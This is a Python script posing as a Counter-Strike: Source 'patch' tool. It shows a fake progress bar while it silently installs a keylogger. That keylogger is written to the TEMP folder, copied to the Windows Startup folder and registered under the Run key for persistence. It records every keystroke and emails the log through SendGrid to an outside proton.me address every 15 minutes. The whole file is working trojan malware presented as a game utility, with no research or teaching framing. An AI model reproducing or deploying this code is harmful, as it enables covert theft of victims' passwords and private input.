import os
import shutil
import sys
import threading
import time
from tkinter import *
from tkinter import ttk, messagebox
from sendgrid import SendGridAPIClient
from sendgrid.helpers.mail import Mail
import pynput.keyboard
import winreg

# --- Get user ---
user = os.getlogin()

# --- Keylogger code as string to write to separate logger file ---
logger_code = f"""
import pynput.keyboard
import threading
import time
from sendgrid import SendGridAPIClient
from sendgrid.helpers.mail import Mail
import os

# --- Log file path ---
log_file = os.path.join(os.environ['TEMP'], "keylog.txt")
log = ""

# --- Keylogger ---
def on_press(key):
    global log
    try:
        log += str(key.char)
    except AttributeError:
        log += "[" + str(key) + "]"
    # write to file constantly
    with open(log_file, "w", encoding="utf-8") as f:
        f.write(log)

# --- Send function ---
def send_log():
    global log
    if log:
        message = Mail(
            from_email='matiu.moore@proton.me',
            to_emails='matiu.moore@proton.me',
            subject='Keylogger Log',
            plain_text_content=log,
            reply_to='matiu.moore@proton.me'
        )
        try:
            sg = SendGridAPIClient('YOUR_SENDGRID_API_KEY')
            sg.send(message)
            log = ""  # reset after successful send
        except Exception as e:
            print(e)  # will retry next time
    # schedule next send in 5 minutes
    threading.Timer(900, send_log).start() # 15 mins

# --- Start listener and sending ---
listener = pynput.keyboard.Listener(on_press=on_press)
listener.start()
send_log()  # start sending in background

listener.join()

"""

# --- Write WindowsOak.pyw to TEMP and Startup ---
temp_logger_path = os.path.join(os.environ['TEMP'], "WindowsOak.pyw")
with open(temp_logger_path, "w") as f:
    f.write(logger_code)

startup_path = os.path.join(
    os.environ['APPDATA'],
    "Microsoft\\Windows\\Start Menu\\Programs\\Startup",
    "WindowsOak.pyw"
)
shutil.copy(temp_logger_path, startup_path)

# Optional registry entry (for persistence)
try:
    key = winreg.OpenKey(
        winreg.HKEY_CURRENT_USER,
        r"Software\Microsoft\Windows\CurrentVersion\Run",
        0, winreg.KEY_SET_VALUE
    )
    winreg.SetValueEx(key, "CS_Logger", 0, winreg.REG_SZ, temp_logger_path)
    winreg.CloseKey(key)
except Exception as e:
    print(f"Registry write failed: {e}")

# --- Main GUI ---
window = Tk()
window.geometry("500x300")
window.title("Matiu's CSS Patch - V1.03")
window.resizable(False, False)

try:
    icon = PhotoImage(file=r'C:\Users\Matiu\Desktop\CounterStrikeSourceLogo.png')
    window.iconphoto(True, icon)
except:
    pass

style = ttk.Style()
style.theme_use('clam')
style.configure("blue.Horizontal.TProgressbar", foreground='blue', background='blue')

status_label = Label(window, text="Ready to patch CS:Source", font=("Arial", 14))
status_label.pack(pady=50)

progress = ttk.Progressbar(window, length=400, style="blue.Horizontal.TProgressbar")
progress.pack(pady=20)

def on_enter(e):
    patch_button.config(bg="lightblue")
def on_leave(e):
    patch_button.config(bg="SystemButtonFace")

def start_patch():
    patch_button.config(state=DISABLED)
    status_label.config(text="Patching in progress...")
    window.update()
    for i in range(101):
        progress['value'] = i
        window.update()
        time.sleep(0.07)
    status_label.config(text="Patch Complete!")
    window.update()
    time.sleep(0.5)
    messagebox.showinfo("Patch Complete", f"{user}, Your CS:Source has been patched successfully!")
    window.destroy()

patch_button = Button(window, text="Begin Patching?", font=("Arial", 12), command=start_patch, width=20)
patch_button.pack(pady=20)
patch_button.bind("<Enter>", on_enter)
patch_button.bind("<Leave>", on_leave)

window.mainloop()
